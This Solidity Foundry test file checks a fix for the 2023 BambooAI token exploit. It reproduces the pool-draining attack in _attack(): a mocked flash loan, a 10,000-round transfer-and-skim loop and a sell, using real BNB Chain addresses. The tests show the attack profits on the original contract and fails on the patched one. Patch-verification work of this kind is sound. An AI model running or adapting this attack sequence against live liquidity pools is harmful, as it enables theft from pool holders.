// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the BambooAI (BAMBOO) exploit, July 2023.
//
// The fix (patch/fix.diff): BambooAI._transfer() no longer calls updatePool(amount), and
// the private updatePool() (which moved amount/100 BAMBOO out of the WBNB/BAMBOO pair's
// balance to a hard-coded address and then called pair.sync()) is deleted. The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/BambooAI.sol)
// compiled with the on-chain contract's exact compiler settings, immutables carried over;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run (the 10,000-round loop needs more than forge's default 2^30 gas, as the PoC does):
// _shared/run_poc.sh 2023-07-Bamboo_exp --gas-limit 3000000000 -vv

IERC20 constant WBNB_T = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IERC20 constant BAMBOO_T = IERC20(0xED56784bC8F2C036f6b0D8E04Cb83C253e4a6A94);
IPancakePair constant PAIR_T = IPancakePair(0x0557713d02A15a69Dea5DD4116047e50F521C1b1);
IPancakeRouter constant ROUTER_T = IPancakeRouter(payable(0x10ED43C718714eb63d5aA57B78B54704E256024E));

contract BambooPatchTest is Test {
    uint256 constant SEED = 4000 ether; // the PoC's "mocked flash loan"
    address constant TARGET = 0xED56784bC8F2C036f6b0D8E04Cb83C253e4a6A94;
    string constant PATCHED_RUNTIME = "patch/runtime/0xed56784bc8f2c036f6b0d8e04cb83c253e4a6a94.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 29_668_034);
        vm.label(address(WBNB_T), "WBNB");
        vm.label(address(BAMBOO_T), "BAMBOO");
        vm.label(address(PAIR_T), "WBNB/BAMBOO Pair");
        vm.label(address(ROUTER_T), "PancakeRouter");
    }

    function _applyPatch() internal {
        vm.etch(TARGET, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _reserves() internal view returns (uint256 rWbnb, uint256 rBamboo) {
        (uint112 r0, uint112 r1,) = PAIR_T.getReserves(); // token0 = WBNB, token1 = BAMBOO
        (rWbnb, rBamboo) = (r0, r1);
    }

    /// The DeFiHackLabs attack from test/Bamboo_exp.sol (testExploit's body), run inline from
    /// this test contract exactly as the PoC does. Same constants, same calls.
    function _attack() internal returns (uint256 rBambooAfterBuy, uint256 rBambooAfterLoop) {
        deal(address(WBNB_T), address(this), SEED); // the PoC's mocked flash loan
        uint256 bambooBalance = BAMBOO_T.balanceOf(address(PAIR_T));

        address[] memory path = new address[](2);
        path[0] = address(WBNB_T);
        path[1] = address(BAMBOO_T);
        uint256[] memory amounts = ROUTER_T.getAmountsIn((bambooBalance * 9) / 10, path);

        WBNB_T.approve(address(ROUTER_T), type(uint256).max);
        ROUTER_T.swapExactTokensForTokens(amounts[1], 0, path, address(this), block.timestamp);
        (, rBambooAfterBuy) = _reserves();

        for (uint256 i; i < 10_000; ++i) {
            BAMBOO_T.transfer(address(PAIR_T), 1_343_870_967_101_818_317);
            PAIR_T.skim(address(this));
        }
        (, rBambooAfterLoop) = _reserves();

        path[0] = address(BAMBOO_T);
        path[1] = address(WBNB_T);
        BAMBOO_T.approve(address(ROUTER_T), type(uint256).max);
        ROUTER_T.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            BAMBOO_T.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
    }

    /// Control: on the original code the pool's BAMBOO reserve is siphoned and its WBNB drained.
    function test_vulnerable_exploitDrainsPool() public {
        uint256 pairWbnbBefore = WBNB_T.balanceOf(address(PAIR_T));
        _attack();
        uint256 end = WBNB_T.balanceOf(address(this));
        emit log_named_decimal_uint("vulnerable: WBNB profit", end - SEED, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB before", pairWbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB after", WBNB_T.balanceOf(address(PAIR_T)), 18);
        assertGt(end, SEED + 200 ether, "vulnerable BambooAI: attacker should net > 200 WBNB");
    }

    /// Patched: the same attack runs to completion but loses WBNB; the pool keeps its WBNB.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWbnbBefore = WBNB_T.balanceOf(address(PAIR_T));
        (, uint256 rBambooBefore) = _reserves();
        (uint256 rBambooAfterBuy, uint256 rBambooAfterLoop) = _attack();
        uint256 end = WBNB_T.balanceOf(address(this));
        (uint256 rWbnbAfter, uint256 rBambooAfter) = _reserves();
        emit log_named_decimal_uint("patched: WBNB end (seed 4000)", end, 18);
        emit log_named_decimal_uint("patched: WBNB loss", SEED - end, 18);
        emit log_named_decimal_uint("patched: pair WBNB before", pairWbnbBefore, 18);
        emit log_named_decimal_uint("patched: pair WBNB after", WBNB_T.balanceOf(address(PAIR_T)), 18);
        emit log_named_decimal_uint("patched: pair BAMBOO reserve before", rBambooBefore, 9);
        emit log_named_decimal_uint("patched: pair BAMBOO reserve after buy", rBambooAfterBuy, 9);
        emit log_named_decimal_uint("patched: pair BAMBOO reserve after 10,000-round loop", rBambooAfterLoop, 9);
        emit log_named_decimal_uint("patched: pair BAMBOO reserve after sell", rBambooAfter, 9);
        assertLt(end, SEED, "attacker must not profit");
        assertGe(WBNB_T.balanceOf(address(PAIR_T)), pairWbnbBefore, "pool must not lose WBNB");
        assertEq(rWbnbAfter, WBNB_T.balanceOf(address(PAIR_T)), "WBNB reserve matches balance");
        assertEq(rBambooAfterLoop, rBambooAfterBuy, "the transfer+skim loop must not move the BAMBOO reserve");
        assertGe(rBambooAfter, rBambooBefore, "BAMBOO reserve must not be siphoned");
    }

    /// The patched token still works: buy, plain wallet transfer (exact amount, pool untouched), sell.
    function test_patched_transferAndTradeStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(address(WBNB_T), alice, 1 ether);

        address[] memory path = new address[](2);
        path[0] = address(WBNB_T);
        path[1] = address(BAMBOO_T);
        vm.startPrank(alice);
        WBNB_T.approve(address(ROUTER_T), type(uint256).max);
        ROUTER_T.swapExactTokensForTokens(1 ether, 0, path, alice, block.timestamp);
        uint256 bought = BAMBOO_T.balanceOf(alice);
        assertGt(bought, 0, "buy works");

        (uint256 rWbnb0, uint256 rBamboo0) = _reserves();
        uint256 pairBamboo0 = BAMBOO_T.balanceOf(address(PAIR_T));
        uint256 sent = bought / 2;
        BAMBOO_T.transfer(bob, sent);
        (uint256 rWbnb1, uint256 rBamboo1) = _reserves();
        assertEq(BAMBOO_T.balanceOf(bob), sent, "bob receives the exact amount");
        assertEq(BAMBOO_T.balanceOf(address(PAIR_T)), pairBamboo0, "a wallet transfer leaves the pair's balance alone");
        assertEq(rWbnb1, rWbnb0, "WBNB reserve unchanged");
        assertEq(rBamboo1, rBamboo0, "BAMBOO reserve unchanged");

        path[0] = address(BAMBOO_T);
        path[1] = address(WBNB_T);
        BAMBOO_T.approve(address(ROUTER_T), type(uint256).max);
        ROUTER_T.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            BAMBOO_T.balanceOf(alice), 0, path, alice, block.timestamp
        );
        vm.stopPrank();
        emit log_named_decimal_uint("patched: alice WBNB after buy 1, send half, sell rest", WBNB_T.balanceOf(alice), 18);
        assertGt(WBNB_T.balanceOf(alice), 0.49 ether, "sell works at a fair price");
        assertLt(WBNB_T.balanceOf(alice), 0.5 ether, "no free value from the round trip");
    }
}
